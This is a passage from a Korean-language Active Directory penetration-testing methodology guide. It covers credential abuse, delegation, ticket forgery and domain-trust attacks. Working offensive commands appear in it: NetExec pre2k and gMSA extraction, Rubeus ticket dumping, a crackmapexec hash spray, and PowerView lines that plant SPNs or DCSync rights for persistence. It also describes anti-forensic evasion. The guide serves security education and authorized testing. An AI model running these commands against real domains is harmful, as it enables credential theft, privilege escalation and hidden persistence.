레거시 조인을 위해 미리 만들어 둔 컴퓨터 계정은 예측 가능한 초기 암호를 그대로 유지할 수 있습니다. NetExec의 `pre2k` 모듈은 특징적인 `userAccountControl` 값인 `4128`(`WORKSTATION_TRUST_ACCOUNT | PASSWD_NOTREQD`)을 식별하고, 끝의 `$`를 제외한 컴퓨터 이름의 소문자 첫 14자로 Kerberos TGT를 요청합니다. 이 UAC 값은 후보를 고르는 기준으로만 사용하세요. **Pre-Windows 2000 Compatible Access** 그룹에 속한다는 이유만으로 암호가 취약하다고 단정해서는 안 됩니다.<sup>[[18]](#references)[[20]](#references)</sup>

인증된 LDAP 열거를 사용해 후보를 테스트하고 성공적으로 획득한 TGT를 저장하세요. `ALL=True`를 지정하면 기본 `4128` 필터에 해당하는 개체 외의 대상까지 테스트 범위가 넓어집니다.<sup>[[18]](#references)</sup>

```bash
netexec ldap dc.corp.local -u auditor -p 'Password!' -M pre2k
netexec ldap dc.corp.local -u auditor -p 'Password!' -M pre2k -o ALL=True

# Validate a candidate explicitly with Kerberos
netexec ldap dc.corp.local -u 'APP01$' -p app01 -k
```

기본 바인드/NTLM 바인드에 실패하더라도 이 취약점이 무효가 되는 것은 **아닙니다** . `-k`, DC로 확인되는 FQDN, 그리고 KDC와 동기화된 시계를 사용해 테스트하세요. 모듈 실행이 성공하면 후보 목록과 획득한 ccache가 `~/.nxc/modules/pre2k/` 아래에 저장됩니다.<sup>[[18]](#references)[[20]](#references)</sup>

컴퓨터 주체를 침해한 후에는 해당 주체의 중첩된 그룹 멤버십과 아웃바운드 권한을 그래프로 살펴보세요. 특히 gMSA의 `msDS-GroupMSAMembership` 보안 설명자에 이름이 포함된 주체는 `msDS-ManagedPassword`를 읽을 수 있습니다. NetExec의 `--gmsa` 출력에는 허용된 주체가 표시되며, 인증하는 컴퓨터에 권한이 있으면 현재 NT 해시가 반환됩니다.<sup>[[19]](#references)[[20]](#references)</sup>

```bash
# Enumerate gMSAs and their password readers with the initial user
netexec ldap dc.corp.local -u auditor -p 'Password!' --gmsa

# Re-query as the compromised computer through Kerberos
netexec ldap dc.corp.local -u 'APP01$' -p app01 -k --gmsa
```

그런 다음 복구한 gMSA를 다른 자격 증명과 마찬가지로 평가하세요. pass-the-hash를 시도하기 전에 로컬/도메인 그룹 멤버십, 로그온 권한, SPN, 위임, 접근 가능한 서비스를 확인하세요. 이 ACL 기반 검색 경로는 KDS 루트 키를 침해한 뒤 관리 암호를 유도하는 [Golden gMSA/dMSA](golden-dmsa-gmsa.md)와는 다릅니다.<sup>[[20]](#references)</sup>

컴퓨터 주체가 다른 컴퓨터 개체나 그룹을 아웃바운드 방식으로 제어할 수도 있습니다. 컴퓨터 주체를 확보한 후에는 중첩된 멤버십과 유효 ACL을 각각 확인하세요. 다른 컴퓨터 개체에 대한 쓰기 권한은 계정 변경으로 이어질 수 있으며, 그룹 멤버십 관리 권한은 로그온 역할로 이어질 수 있습니다. 스테이징 계정 플래그, 예측 가능한 명명 규칙 또는 `GenericWrite` 엣지만으로는 전체 경로가 입증되지 않습니다.

파일, 공유 폴더 또는 백업에 저장된 `msDS-ManagedPassword` blob의 읽기 가능한 사본은 별도의 노출 경로입니다. LDAP 읽기 ACL은 다른 곳에 저장된 사본을 보호할 수 없습니다. 해석하기 전에 데이터가 관리형 암호 blob인지 확인하고, 이를 승인된 LDAP 읽기 및 KDS 루트 키 파생과 구분하세요.

### Kerberoast

Kerberoasting은 사용자 계정에 연결된 서비스에서 사용하는 **TGS 티켓**을 획득한 다음, 사용자 암호를 기반으로 하는 티켓 암호화를 **오프라인**에서 해독하는 공격입니다.

자세한 내용은 다음을 참조하세요:


{{#ref}}
kerberoast.md
{{#endref}}

### <span class="translation-source-anchor" id="remote-connection-rdp-ssh-ftp-win-rm-etc"></span>원격 연결(RDP, SSH, FTP, Win-RM 등)

자격 증명을 확보했다면 접근할 수 있는 **머신**이 있는지 확인할 수 있습니다. 이를 위해 **CrackMapExec**를 사용해 포트 스캔 결과에 따라 여러 프로토콜로 여러 서버에 연결을 시도할 수 있습니다.

### <span class="translation-source-anchor" id="local-privilege-escalation"></span>로컬 권한 상승

일반 도메인 사용자로서 자격 증명이나 세션을 탈취했고 **도메인의 어떤 머신이든** 접근할 수 있다면, 로컬에서 **권한을 상승시키고 자격 증명을 수집할** 경로를 찾으세요. 로컬 관리자 권한이 있으면 메모리(LSASS)와 로컬 저장소(SAM)에서 **다른 사용자의 해시를 덤프**할 수 있습니다.

이 책에는 [**Windows 로컬 권한 상승**](../windows-local-privilege-escalation/index.html)과 [**체크리스트**](../checklist-windows-privilege-escalation.md)를 다루는 전체 페이지가 있습니다. 또한 [**WinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite)를 사용하는 것도 잊지 마세요.

### <span class="translation-source-anchor" id="current-session-tickets"></span>현재 세션 티켓

현재 사용자의 **예상치 못한 리소스에 접근할 권한을 부여하는** **티켓**을 찾을 가능성은 **매우 낮지만** , 다음과 같이 확인해 볼 수 있습니다:

```bash
## List all tickets (if not admin, only current user tickets)
.\Rubeus.exe triage
## Dump the interesting one by luid
.\Rubeus.exe dump /service:krbtgt /luid:<luid> /nowrap
[IO.File]::WriteAllBytes("ticket.kirbi", [Convert]::FromBase64String("<BASE64_TICKET>"))
```

### <span class="translation-source-anchor" id="ntlm-relay-1"></span>NTLM 릴레이

도메인 자격 증명이나 사용자 세션이 있다면 NTLM [**릴레이 공격**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#relay-attack)을 다시 살펴보세요: 인증된 열거 및 강제 유도 기법을 사용하면 인증되지 않은 정찰 단계에서는 이용할 수 없었던 릴레이 경로가 드러날 수 있습니다.

### <span class="translation-source-anchor" id="looks-for-creds-in-computer-shares--smb-shares"></span>컴퓨터 공유에서 자격 증명 찾기 | SMB 공유

기본 자격 증명을 확보했다면 AD 내부에서 **공유 중인 흥미로운 파일**을 **찾을** 수 있는지 확인해야 합니다. 수동으로도 할 수 있지만, 매우 지루하고 반복적인 작업입니다(확인해야 할 문서가 수백 개라면 더욱 그렇습니다).

[**사용할 수 있는 도구는 이 링크에서 확인하세요.**](../../network-services-pentesting/pentesting-smb/index.html#domain-shared-folders-search)

### <span class="translation-source-anchor" id="steal-ntlm-creds-1"></span>NTLM 자격 증명 탈취

다른 PC나 공유 폴더에 **접근할 수 있다면** SCF 파일 같은 **파일을 배치**할 수 있습니다. 이 파일에 누군가 접근하면 **사용자를 대상으로 NTLM 인증이 트리거**되므로, 이를 해독하기 위해 **NTLM 챌린지**를 **탈취**할 수 있습니다:


{{#ref}}
../ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

### <span class="translation-source-anchor" id="cve-2021-1675cve-2021-34527-printnightmare"></span>CVE-2021-1675/CVE-2021-34527 프린트나이트메어

이 취약점을 이용하면 인증된 사용자 누구나 **도메인 컨트롤러를 침해할 수 있었습니다**.


{{#ref}}
printnightmare.md
{{#endref}}

## <span class="translation-source-anchor" id="privilege-escalation-on-active-directory-with-privileged-credentialssession"></span>권한이 있는 자격 증명/세션을 이용한 Active Directory 권한 상승

**다음 기법을 수행하려면 일반 도메인 사용자 권한만으로는 부족하며, 이러한 공격을 수행하기 위한 특별한 권한이나 자격 증명이 필요합니다.**

### <span class="translation-source-anchor" id="hash-extraction"></span>해시 추출

**로컬 관리자 계정을 일부 침해하는 데** 성공했다면 좋겠습니다. [AsRepRoast](asreproast.md), [암호 스프레이](password-spraying.md), [Kerberoast](kerberoast.md), 릴레이를 포함한 [Responder](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md), [EvilSSDP](../../network-services-pentesting/1900-udp-ssdp-upnp-spoofing.md), [로컬에서 권한을 상승](../windows-local-privilege-escalation/index.html)하는 방법을 사용했을 것입니다.\
그런 다음 메모리와 로컬에 있는 모든 해시를 덤프합니다.\
[**해시를 얻는 다양한 방법은 이 페이지를 참조하세요.**](https://github.com/carlospolop/hacktricks/blob/master/windows-hardening/active-directory-methodology/broken-reference/README.md)

### <span class="translation-source-anchor" id="pass-the-hash"></span>해시 전달

**사용자 해시를 얻으면** 이를 사용해 해당 사용자를 **가장할** 수 있습니다.\
해당 **해시**를 사용해 **NTLM 인증을** **수행**할 **도구**를 사용하거나 **또는** 새 **세션 로그온**을 만들고 해당 **해시**를 **LSASS** 내부에 **주입**할 수 있습니다, 그러면 **NTLM 인증이 수행될 때마다** 해당 **해시가 사용됩니다.** 마지막 방법은 mimikatz가 사용하는 방식입니다.\
[**자세한 내용은 이 페이지를 참조하세요.**](../ntlm/index.html#pass-the-hash)

### <span class="translation-source-anchor" id="over-pass-the-hashpass-the-key"></span>해시 오버패스/키 패스

이 공격은 일반적인 NTLM 프로토콜을 통한 해시 전달(Pass The Hash)의 대안으로, **사용자의 NTLM 해시를 사용해 Kerberos 티켓을 요청**하는 것을 목표로 합니다. 따라서 NTLM 프로토콜이 비활성화되어 있고 인증 프로토콜로 **Kerberos만 허용되는** 네트워크에서 특히 **유용할 수 있습니다** .


{{#ref}}
over-pass-the-hash-pass-the-key.md
{{#endref}}

### <span class="translation-source-anchor" id="pass-the-ticket"></span>티켓 전달

**티켓 전달(Pass The Ticket, PTT)** 공격 방식에서 공격자는 사용자의 비밀번호나 해시 값 대신 **사용자의 인증 티켓을 탈취**합니다. 탈취한 티켓을 사용해 **사용자를 가장**하고, 네트워크 내 리소스와 서비스에 무단으로 접근합니다.


{{#ref}}
pass-the-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="credentials-reuse"></span>자격 증명 재사용

**로컬 관리자**의 **해시**나 **비밀번호**를 알고 있다면, 이를 사용해 다른 **PC**에 **로컬로 로그인**해 보세요.

```bash
# Local Auth Spray (once you found some local admin pass or hash)
## --local-auth flag indicate to only try 1 time per machine
crackmapexec smb --local-auth 10.10.10.10/23 -u administrator -H 10298e182387f9cab376ecd08491764a0 | grep +
```

> [!WARNING]
> 이 방법은 **흔적이 많이 남고** , **LAPS**로 **방지할 수 있다**는 점에 유의하세요.

### <span class="translation-source-anchor" id="mssql-abuse--trusted-links"></span>MSSQL 악용 및 신뢰된 링크

사용자에게 **MSSQL 인스턴스에 액세스할** 권한이 있다면, 이를 이용해 MSSQL 호스트에서(SA로 실행 중인 경우) **명령을 실행**하거나, NetNTLM **해시를** **탈취**하거나 **릴레이** **공격**을 수행할 수도 있습니다.\
MSSQL 인스턴스가 다른 인스턴스의 데이터베이스 링크를 통해 신뢰 관계를 맺고 있다면, 연결된 데이터베이스에 대한 권한이 있는 사용자는 **이 신뢰 관계를 이용해 다른 인스턴스에서 쿼리를 실행**할 수 있습니다. 이러한 트러스트는 연쇄적으로 연결될 수 있으며, 결국 사용자가 명령을 실행할 수 있는 잘못 구성된 데이터베이스에 도달할 수도 있습니다.\
**데이터베이스 간 연결은 포리스트 트러스트를 통해서도 작동합니다.**


{{#ref}}
abusing-ad-mssql.md
{{#endref}}

### <span class="translation-source-anchor" id="it-assetdeployment-platforms-abuse"></span>IT 자산/배포 플랫폼 악용

타사 인벤토리 및 배포 제품군은 자격 증명과 코드 실행으로 이어지는 강력한 경로를 노출하는 경우가 많습니다. 다음을 참조하세요:

{{#ref}}
sccm-management-point-relay-sql-policy-secrets.md
{{#endref}}

{{#ref}}
lansweeper-security.md
{{#endref}}

### <span class="translation-source-anchor" id="unconstrained-delegation"></span>무제약 위임

[ADS_UF_TRUSTED_FOR_DELEGATION](<https://msdn.microsoft.com/en-us/library/aa772300(v=vs.85).aspx>) 특성이 있는 컴퓨터 개체를 찾았고 해당 컴퓨터에서 도메인 권한을 보유한 경우, 컴퓨터에 로그인하는 모든 사용자의 메모리에서 TGT를 덤프할 수 있습니다.\
따라서 **도메인 관리자가 해당 컴퓨터에 로그인하면**, 그의 TGT를 덤프하고 [티켓 전달](pass-the-ticket.md)을 사용해 그를 가장할 수 있습니다.\
제약 위임을 이용하면 **인쇄 서버를 자동으로 장악**할 수도 있습니다(바라건대 도메인 컨트롤러이기를 바랍니다).


{{#ref}}
unconstrained-delegation.md
{{#endref}}

### <span class="translation-source-anchor" id="constrained-delegation"></span>제약 위임

사용자나 컴퓨터에 "제약 위임" 권한이 있으면 **컴퓨터의 특정 서비스에 액세스할 때 어떤 사용자든 가장**할 수 있습니다.\
그런 다음 이 사용자/컴퓨터의 **해시를 탈취하면** (도메인 관리자까지 포함해) **어떤 사용자든 가장**하여 특정 서비스에 액세스할 수 있습니다.


{{#ref}}
constrained-delegation.md
{{#endref}}

### <span class="translation-source-anchor" id="resourced-based-constrain-delegation"></span>리소스 기반 제약 위임

원격 컴퓨터의 Active Directory 개체에 대한 **쓰기** 권한이 있으면 **상승된 권한**으로 코드를 실행할 수 있습니다:


{{#ref}}
resource-based-constrained-delegation.md
{{#endref}}

### <span class="translation-source-anchor" id="permissionsacls-abuse"></span>권한/ACL 악용

침해된 사용자는 일부 도메인 개체에 대해 **유용한 권한**을 보유하고 있을 수 있으며, 이를 통해 나중에 측면으로 **이동**하거나 권한을 **상승**할 수 있습니다.


{{#ref}}
acl-persistence-abuse/
{{#endref}}

### <span class="translation-source-anchor" id="printer-spooler-service-abuse"></span>프린터 스풀러 서비스 악용

도메인 내에서 **수신 대기 중인 스풀러 서비스**를 발견하면 이를 **악용**해 **새 자격 증명을 획득**하고 **권한을 상승**시킬 수 있습니다.


{{#ref}}
printers-spooler-service-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="third-party-sessions-abuse"></span>타사 세션 악용

**다른 사용자**가 **침해된** 컴퓨터에 **액세스**하면, 메모리에서 자격 증명을 **수집**할 수 있을 뿐 아니라 **그들의 프로세스에 비콘을 삽입**해 가장할 수도 있습니다.\
일반적으로 사용자는 RDP를 통해 시스템에 액세스합니다. 따라서 타사 RDP 세션에서 수행할 수 있는 몇 가지 공격 방법을 소개합니다:


{{#ref}}
rdp-sessions-abuse.md
{{#endref}}

### LAPS

**LAPS**는 도메인에 가입된 컴퓨터의 **로컬 관리자 암호**를 관리하는 시스템으로, 암호가 **무작위로 생성**되고 고유하며 자주 **변경**되도록 합니다. 이러한 암호는 Active Directory에 저장되며, 권한이 부여된 사용자만 액세스할 수 있도록 ACL을 통해 액세스가 제어됩니다. 이러한 암호에 접근할 수 있는 충분한 권한이 있으면 다른 컴퓨터로 이동할 수 있습니다.


{{#ref}}
laps.md
{{#endref}}

### <span class="translation-source-anchor" id="certificate-theft"></span>인증서 탈취

인증서 탈취 또는 템플릿 악용을 시도하기 전에 AD CS 등록, 인증서 매핑 및 열거에 관한 내용은 [AD 인증서 개요](ad-certificates.md)를 참조하세요.

침해된 컴퓨터에서 **인증서를 수집하는 것**은 환경 내에서 권한을 상승시키는 한 가지 방법일 수 있습니다:


{{#ref}}
ad-certificates/certificate-theft.md
{{#endref}}

### <span class="translation-source-anchor" id="certificate-templates-abuse"></span>인증서 템플릿 악용

**취약한 템플릿**이 구성되어 있으면 이를 악용해 권한을 상승시킬 수 있습니다:


{{#ref}}
ad-certificates/domain-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="post-exploitation-with-high-privilege-account"></span>높은 권한 계정을 이용한 침해 후 활동

### <span class="translation-source-anchor" id="dumping-domain-credentials"></span>도메인 자격 증명 덤프

**도메인 관리자** 권한, 또는 더 나아가 **엔터프라이즈 관리자** 권한을 얻으면 **도메인 데이터베이스**인 _ntds.dit_ 를 **덤프**할 수 있습니다.

[**DCSync 공격에 대한 자세한 내용은 여기에서 확인할 수 있습니다**](dcsync.md).

[**NTDS.dit 탈취 방법에 대한 자세한 내용은 여기에서 확인할 수 있습니다**](https://github.com/carlospolop/hacktricks/blob/master/windows-hardening/active-directory-methodology/broken-reference/README.md)

`ntds.dit`과 `SYSTEM` 하이브가 들어 있는 읽을 수 있는 백업 아카이브는 추출 전이라도 노출된 디렉터리 자료로 간주해야 합니다. 오래된 암호 해시라고 해서 다른 개체 속성이 안전한 것은 아닙니다. `description`과 같은 필드에 자격 증명이나 운영 관련 메모가 포함될 수 있습니다. 먼저 아카이브 구성원의 이름을 확인하고, 추출한 데이터베이스 내용이 일반적인 열거 결과에 포함되지 않도록 하세요.

### <span class="translation-source-anchor" id="privesc-as-persistence"></span>지속성 확보를 위한 권한 상승

앞서 설명한 일부 기법을 지속성 확보에 사용할 수 있습니다.\
예를 들면 다음과 같습니다:

- 사용자가 [**Kerberoast**](kerberoast.md)에 취약하도록 만들기

  ```bash
  Set-DomainObject -Identity <username> -Set @{serviceprincipalname="fake/NOTHING"}r
  ```

- 사용자가 [**ASREPRoast**](asreproast.md)에 취약하도록 만들기

  ```bash
  Set-DomainObject -Identity <username> -XOR @{UserAccountControl=4194304}
  ```

- 사용자에게 [**DCSync**](#dcsync) 권한 부여하기

  ```bash
  Add-DomainObjectAcl -TargetIdentity "DC=SUB,DC=DOMAIN,DC=LOCAL" -PrincipalIdentity bfarmer -Rights DCSync
  ```

### <span class="translation-source-anchor" id="silver-ticket"></span>실버 티켓

**실버 티켓 공격**은 **NTLM 해시** (예: **컴퓨터 계정의 해시**)를 사용해 특정 서비스에 대한 **유효한 서비스 티켓 발급 티켓(TGS)** 을 생성합니다. 이 방법은 **서비스 권한에 접근**하는 데 사용됩니다.


{{#ref}}
silver-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="golden-ticket"></span>골든 티켓

**골든 티켓 공격**은 공격자가 Active Directory(AD) 환경에서 **krbtgt 계정의 NTLM 해시**에 접근하는 공격입니다. 이 계정은 AD 네트워크 내 인증에 필수적인 모든 **티켓 발급 티켓(TGT)** 에 서명하는 데 사용되므로 특별합니다.

공격자는 이 해시를 얻으면 원하는 계정의 **TGT**를 만들 수 있습니다(실버 티켓 공격).


{{#ref}}
golden-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="diamond-ticket"></span>다이아몬드 티켓

이는 일반적인 골든 티켓 탐지 메커니즘을 **우회하는 방식으로 위조된 골든 티켓과 유사합니다.**


{{#ref}}
diamond-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="certificates-account-persistence"></span>**인증서를 이용한 계정 지속성**

**계정의 인증서를 보유하거나 인증서를 요청할 수 있으면** 사용자의 계정에 지속적으로 접근할 수 있는 매우 좋은 방법입니다(사용자가 비밀번호를 변경하더라도 마찬가지입니다).


{{#ref}}
ad-certificates/account-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="certificates-domain-persistence"></span>**인증서를 이용한 도메인 지속성**

**인증서를 사용해 도메인 내에서 높은 권한을 지속적으로 유지할 수도 있습니다.**


{{#ref}}
ad-certificates/domain-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="adminsdholder-group"></span>AdminSDHolder 그룹

Active Directory의 **AdminSDHolder** 개체는 **권한 있는 그룹** (예: 도메인 관리자 및 엔터프라이즈 관리자)에 표준 **액세스 제어 목록(ACL)** 을 적용하여 무단 변경을 방지합니다. 하지만 이 기능은 악용될 수 있습니다. 공격자가 AdminSDHolder의 ACL을 수정해 일반 사용자에게 모든 권한을 부여하면, 해당 사용자는 모든 권한 있는 그룹을 광범위하게 제어할 수 있게 됩니다. 보호를 위해 마련된 이 보안 조치는 면밀히 모니터링하지 않으면 오히려 역효과를 내어 부당한 접근을 허용할 수 있습니다.

[**AdminDSHolder 그룹에 대한 자세한 내용은 여기에서 확인하세요.**](privileged-groups-and-token-privileges.md#adminsdholder-group)

### <span class="translation-source-anchor" id="dsrm-credentials"></span>DSRM 자격 증명

모든 **도메인 컨트롤러(DC)** 에는 **로컬 관리자** 계정이 있습니다. 이러한 컴퓨터에서 관리자 권한을 획득하면 **mimikatz**를 사용해 로컬 Administrator 해시를 추출할 수 있습니다. 그런 다음 레지스트리를 수정해 **이 비밀번호를 사용할 수 있도록 설정**하면 로컬 Administrator 계정에 원격으로 접근할 수 있습니다.


{{#ref}}
dsrm-credentials.md
{{#endref}}

### <span class="translation-source-anchor" id="acl-persistence"></span>ACL 지속성

특정 도메인 개체에 대해 **사용자**에게 **특별 권한**을 **부여**하면, 해당 사용자가 **나중에 권한을 상승**시킬 수 있습니다.


{{#ref}}
acl-persistence-abuse/
{{#endref}}

### <span class="translation-source-anchor" id="security-descriptors"></span>보안 설명자

**보안 설명자**는 **개체**가 다른 **개체** **에 대해** 갖는 **권한**을 **저장**하는 데 사용됩니다. 개체의 **보안 설명자**를 **조금**만 **변경**해도 권한 있는 그룹의 구성원이 되지 않고 해당 개체에 대해 매우 유용한 권한을 얻을 수 있습니다.


{{#ref}}
security-descriptors.md
{{#endref}}

### <span class="translation-source-anchor" id="dynamic-objects-anti-forensics--evasion"></span>동적 개체를 이용한 포렌식 방해/탐지 회피

`dynamicObject` 보조 클래스를 악용해 `entryTTL`/`msDS-Entry-Time-To-Die`를 설정한 수명이 짧은 보안 주체/GPO/DNS 레코드를 만듭니다. 이들은 삭제 흔적을 남기지 않고 스스로 삭제되어 LDAP 증거를 지우지만, 고아 SID, 손상된 `gPLink` 참조 또는 캐시된 DNS 응답(예: AdminSDHolder ACE 오염, 악성 `gPCFileSysPath` 리디렉션 또는 AD 통합 DNS 리디렉션)은 남습니다.

{{#ref}}
ad-dynamic-objects-anti-forensics.md
{{#endref}}

### <span class="translation-source-anchor" id="skeleton-key"></span>스켈레톤 키

메모리의 **LSASS**를 수정해 **범용 암호**를 설정하면 모든 도메인 계정에 액세스할 수 있습니다.


{{#ref}}
skeleton-key.md
{{#endref}}

### <span class="translation-source-anchor" id="custom-ssp"></span>사용자 지정 SSP

[SSP(Security Support Provider)가 무엇인지 여기에서 알아보세요.](../authentication-credentials-uac-and-efs/index.html#security-support-provider-interface-sspi)\
컴퓨터에 액세스하는 데 사용되는 **자격 증명**을 **평문**으로 **수집**하도록 **자체 SSP**를 만들 수 있습니다.


{{#ref}}
custom-ssp.md
{{#endref}}

### DCShadow

이 방식은 AD에 **새 도메인 컨트롤러**를 등록한 뒤 이를 사용해 지정된 개체의 특성(SIDHistory, SPN 등)을 **푸시**하며, **수정 사항**에 관한 **로그**를 **남기지 않습니다** . **DA** 권한이 있어야 하며 **루트 도메인** 안에 있어야 합니다.\
잘못된 데이터를 사용하면 꽤 보기 흉한 로그가 남는다는 점에 유의하세요.


{{#ref}}
dcshadow.md
{{#endref}}

### <span class="translation-source-anchor" id="laps-persistence"></span>LAPS 지속성 유지

앞서 **LAPS 암호를 읽을 권한이 충분한 경우** 권한을 어떻게 상승시킬 수 있는지 살펴보았습니다. 하지만 이러한 암호는 **지속성을 유지**하는 데도 사용할 수 있습니다.\
확인:


{{#ref}}
laps.md
{{#endref}}

## <span class="translation-source-anchor" id="forest-privilege-escalation---domain-trusts"></span>포리스트 권한 상승 - 도메인 트러스트

Microsoft는 **포리스트**를 보안 경계로 간주합니다. 따라서 **단일 도메인이 침해되면 포리스트 전체가 침해될 가능성이 있습니다**.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="basic-information"></span>기본 정보

[**도메인 트러스트**](<http://technet.microsoft.com/en-us/library/cc759554(v=ws.10).aspx>)는 한 **도메인**의 사용자가 다른 **도메인**의 리소스에 액세스할 수 있도록 하는 보안 메커니즘입니다. 이는 두 도메인의 인증 시스템을 연결해 인증 확인이 원활하게 이루어지도록 합니다. 도메인 간에 트러스트를 설정하면 트러스트의 무결성 유지에 중요한 특정 **키**를 **도메인 컨트롤러(DC)** 간에 교환하고 보관합니다.

일반적인 상황에서 사용자가 **신뢰 도메인**의 서비스에 액세스하려면 먼저 자기 도메인의 DC에 **영역 간 TGT**라는 특수 티켓을 요청해야 합니다. 이 TGT는 양쪽 도메인이 합의한 공유 **키**로 암호화됩니다. 그런 다음 사용자는 이 TGT를 **신뢰 도메인의 DC**에 제출해 서비스 티켓(**TGS**)을 받습니다. 신뢰 도메인의 DC가 영역 간 TGT를 성공적으로 검증하면 TGS를 발급하여 사용자에게 해당 서비스에 대한 액세스 권한을 부여합니다.

**단계**:

1. **도메인 1**의 **클라이언트 컴퓨터**가 **NTLM 해시**를 사용해 **도메인 컨트롤러(DC1)** 에 **티켓 부여 티켓(TGT)** 을 요청하면서 프로세스가 시작됩니다.
2. 클라이언트 인증에 성공하면 DC1은 새 TGT를 발급합니다.
3. 그런 다음 클라이언트는 **도메인 간 TGT**를 DC1에 요청합니다. 이는 **도메인 2**의 리소스에 액세스하는 데 필요합니다.
4. 도메인 간 TGT는 양방향 도메인 트러스트의 일부로 DC1과 DC2가 공유하는 **트러스트 키**로 암호화됩니다.
5. 클라이언트는 도메인 간 TGT를 **도메인 2의 도메인 컨트롤러(DC2)** 로 가져갑니다.
6. DC2는 공유 트러스트 키를 사용해 도메인 간 TGT를 확인하고, 유효한 경우 클라이언트가 액세스하려는 도메인 2의 서버에 대한 **티켓 발급 서비스(TGS)** 티켓을 발급합니다.
7. 마지막으로 클라이언트는 이 TGS를 서버에 제시하여 도메인 2의 서비스에 액세스합니다. TGS는 서버 계정의 해시로 암호화됩니다.

### <span class="translation-source-anchor" id="different-trusts"></span>다양한 트러스트

**트러스트는 단방향 또는 양방향일 수 있다**는 점을 알아두는 것이 중요합니다. 양방향 옵션에서는 두 도메인이 서로를 신뢰하지만, **단방향** 트러스트 관계에서는 한 도메인이 **신뢰받는** 도메인이고 다른 도메인은 **신뢰하는** 도메인입니다. 후자의 경우, **신뢰받는 도메인에서 신뢰하는 도메인 내부의 리소스에만 액세스할 수 있습니다**.

도메인 A가 도메인 B를 신뢰한다면 A는 신뢰하는 도메인이고 B는 신뢰받는 도메인입니다. 또한 **도메인 A**에서는 **아웃바운드 트러스트**이며, **도메인 B**에서는 **인바운드 트러스트**입니다.

**다양한 트러스트 관계**

- **부모-자식 트러스트**: 같은 포리스트 내에서 흔히 사용하는 구성으로, 자식 도메인은 부모 도메인과 자동으로 양방향 전이 트러스트를 맺습니다. 즉, 인증 요청이 부모 도메인과 자식 도메인 사이에서 원활하게 전달될 수 있습니다.
- **교차 링크 트러스트**: "바로 가기 트러스트"라고도 하며, 참조 처리 속도를 높이기 위해 자식 도메인 간에 설정합니다. 복잡한 포리스트에서는 일반적으로 인증 참조가 포리스트 루트까지 올라간 다음 대상 도메인으로 내려가야 합니다. 교차 링크를 만들면 경로가 짧아져 지리적으로 분산된 환경에서 특히 유용합니다.
- **외부 트러스트**: 서로 관련이 없는 다른 도메인 간에 설정하며, 본질적으로 비전이적입니다. [Microsoft 설명서](<https://technet.microsoft.com/en-us/library/cc773178(v=ws.10).aspx>)에 따르면, 외부 트러스트는 포리스트 트러스트로 연결되지 않은 현재 포리스트 외부 도메인의 리소스에 액세스할 때 유용합니다. 외부 트러스트에서는 SID 필터링을 통해 보안을 강화합니다.
- **트리 루트 트러스트**: 포리스트 루트 도메인과 새로 추가된 트리 루트 간에 자동으로 설정됩니다. 일반적으로 자주 접하지는 않지만, 트리 루트 트러스트는 포리스트에 새 도메인 트리를 추가할 때 중요합니다. 이를 통해 새 트리는 고유한 도메인 이름을 유지하고 양방향 전이성을 보장할 수 있습니다. 자세한 내용은 [Microsoft 가이드](<https://technet.microsoft.com/en-us/library/cc773178(v=ws.10).aspx>)에서 확인할 수 있습니다.
- **포리스트 트러스트**: 두 포리스트 루트 도메인 간에 설정되는 양방향 전이 트러스트로, 보안 강화를 위해 SID 필터링도 적용합니다.
- **MIT 트러스트**: Windows가 아닌 [RFC4120을 준수하는](https://tools.ietf.org/html/rfc4120) Kerberos 도메인과 설정하는 트러스트입니다. MIT 트러스트는 좀 더 전문적인 용도로, Windows 생태계 외부의 Kerberos 기반 시스템과 통합해야 하는 환경을 위한 것입니다.

#### <span class="translation-source-anchor" id="other-differences-in-trusting-relationships"></span>**트러스트 관계**의 다른 차이점

- 신뢰 관계는 **전이적**일 수도 있습니다(A가 B를 신뢰하고, B가 C를 신뢰하면 A도 C를 신뢰함). 아니면 **비전이적**일 수도 있습니다.
- 신뢰 관계는 **양방향 신뢰** (서로를 신뢰함) 또는 **단방향 신뢰** (둘 중 한쪽만 다른 쪽을 신뢰함)로 설정할 수 있습니다.

### <span class="translation-source-anchor" id="attack-path"></span>공격 경로

1. 신뢰 관계 **열거**
2. **보안 주체** (사용자/그룹/컴퓨터)가 **다른 도메인**의 리소스에 **접근**할 수 있는지 확인합니다. ACE 항목을 통해서일 수도 있고, 다른 도메인의 그룹에 속해 있을 수도 있습니다. **도메인 간 관계**를 찾아보세요(아마도 이를 위해 신뢰 관계가 생성되었을 것입니다).
   1. 이 경우에는 kerberoast도 다른 방법이 될 수 있습니다.
3. 도메인 간 **피벗**할 수 있는 **계정**을 **침해**합니다.

다른 도메인의 리소스에 접근할 수 있는 공격자는 주로 다음 세 가지 메커니즘을 이용합니다.

- **로컬 그룹 구성원 자격**: 보안 주체를 컴퓨터의 로컬 그룹(예: 서버의 “Administrators” 그룹)에 추가하여 해당 컴퓨터를 상당히 높은 수준으로 제어하도록 할 수 있습니다.
- **외부 도메인 그룹 구성원 자격**: 보안 주체는 외부 도메인 내 그룹의 구성원이 될 수도 있습니다. 그러나 이 방법의 효과는 신뢰 관계의 유형과 그룹의 범위에 따라 달라집니다.
- **액세스 제어 목록(ACL)**: 보안 주체가 **ACL**에 지정될 수 있습니다. 특히 **DACL** 내 **ACE**의 주체로 지정되어 특정 리소스에 대한 접근 권한을 얻을 수 있습니다. ACL, DACL, ACE의 작동 방식을 더 자세히 알아보려는 분들에게는 “[An ACE Up The Sleeve](https://specterops.io/assets/resources/an_ace_up_the_sleeve.pdf)” 백서가 매우 유용한 자료입니다.<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="find-external-usersgroups-with-permissions"></span>권한이 있는 외부 사용자/그룹 찾기

